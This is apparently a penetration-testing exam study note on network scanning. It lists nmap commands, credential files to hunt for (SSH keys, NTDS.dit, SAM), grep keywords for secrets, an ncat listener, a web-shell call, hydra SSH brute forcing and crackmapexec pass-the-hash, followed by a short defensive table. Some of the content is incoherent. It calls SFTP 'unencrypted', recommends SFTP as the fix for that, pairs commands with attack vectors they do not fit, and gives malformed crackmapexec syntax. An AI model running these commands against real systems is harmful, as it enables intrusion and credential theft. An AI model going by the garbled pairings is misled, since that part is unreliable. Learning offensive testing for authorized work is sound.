```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Network Scanning"
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# Network Scanning

> **🎯 Objective:** Conduct a thorough network scan to identify live hosts, open ports, and services.

---

## 📋 Overview

Network scanning is the initial phase of penetration testing where you gather information about the target environment. This includes identifying active hosts, open ports, and running services on those hosts.

**Key Concepts:**
- Network Scanning
- Port Scanning
- Service Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sn 192.168.1.0/24
```

### Service-Specific Enumeration
```bash
nmap -sV -p 80,443 192.168.1.10
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unencrypted SFTP | Data exposure | High |
| Outdated Apache Server | Remote code execution | Critical |
| Weak SSH Passwords | Unauthorized access | Medium |

### Misconfiguration Checklist
- [ ] Open RDP ports without authentication
- [ ] Default credentials on services
- [ ] Insecure file permissions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Unencrypted SFTP
```bash
ncat --ssl -lvvp 2222
```

### Attack Vector 2: Outdated Apache Server
```bash
curl http://target-ip/shell.php?cmd=id
```

### Attack Vector 3: Weak SSH Passwords
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```

### Persistence & Lateral Movement
```bash
crackmapexec smb //target-ip/Administrator$ --hashes=HASH:LMHASH --shares
```

---

## 🗺️ Exam Mental Model

```text
Network Scanning -> Port Scanning -> Service Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Network Scanning Rule of Thumb
> Always start with a basic ping sweep to identify live hosts before diving into detailed port and service scans.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unencrypted SFTP | IDS/IPS alerts on unencrypted traffic | Use encrypted protocols like SFTP or FTPS |
| Outdated Apache Server | Regular vulnerability scanning | Keep software up-to-date and patch regularly |
| Weak SSH Passwords | Intrusion detection systems (IDS) | Implement strong password policies and use multi-factor authentication |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `nmap` for initial reconnaissance.
> 2. Look for default credentials and misconfigurations.
> 3. Exploit findings to gain access and escalate privileges.

---

## 🔗 Related Topics

- [[Port Scanning Techniques]]
- [[Service Enumeration Methods]]
- [[Exploitation Basics]]

---

## 🧪 Practice

- [ ] HTB Room: Network Scan
- [ ] CTF Challenge: Port Reconnaissance
- [ ] Reproduce exploit manually without tools
```